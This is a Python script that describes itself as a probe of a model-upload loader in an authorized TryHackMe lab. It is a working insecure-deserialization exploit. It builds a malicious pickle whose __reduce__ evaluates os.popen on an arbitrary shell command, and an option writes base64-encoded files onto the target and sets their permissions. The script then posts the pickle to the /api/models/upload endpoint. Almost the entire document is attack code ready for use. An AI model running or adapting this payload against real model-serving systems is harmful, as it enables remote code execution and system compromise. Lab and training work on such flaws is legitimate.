#!/usr/bin/env python3
"""Probe Dotwut's ModelForge upload loader in the authorized THM room."""

import argparse
import base64
import pickle
import shlex
import sys
from pathlib import Path

import requests


class Probe:
    def __init__(self, command: str):
        self.command = command

    def __reduce__(self):
        expression = (
            "type(__import__('os').popen("
            + repr(self.command)
            + ").read().strip(), (object,), {})()"
        )
        return eval, (expression,)


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("host", help="Lab Machine IP")
    parser.add_argument("command", nargs="?", help="Shell command executed by the lab loader")
    parser.add_argument("--write-file", type=Path, help="Local file to copy into the lab container")
    parser.add_argument("--target-path", help="Absolute destination for --write-file")
    parser.add_argument("--mode", default="755", help="Octal file permissions for --write-file")
    args = parser.parse_args()

    if args.write_file:
        if not args.target_path or args.command:
            parser.error("--write-file requires --target-path and no command")
        if len(args.mode) not in (3, 4) or any(d not in "01234567" for d in args.mode):
            parser.error("--mode must be a 3- or 4-digit octal value")
        data = base64.b64encode(args.write_file.read_bytes()).decode("ascii")
        path = shlex.quote(args.target_path)
        parent = shlex.quote(str(Path(args.target_path).parent))
        command = (
            f"mkdir -p {parent}; printf %s {data} | base64 -d > {path}; "
            f"chmod {args.mode} {path}; echo written"
        )
    elif args.command and not args.target_path:
        command = args.command
    else:
        parser.error("provide command, or --write-file with --target-path")

    payload = pickle.dumps(Probe(command), protocol=4)
    response = requests.post(
        f"http://{args.host}/api/models/upload",
        files={"file": ("probe.bin", payload, "application/octet-stream")},
        timeout=15,
    )
    print(f"HTTP {response.status_code}")
    print(response.text)
    return 0 if response.ok else 1


if __name__ == "__main__":
    sys.exit(main())
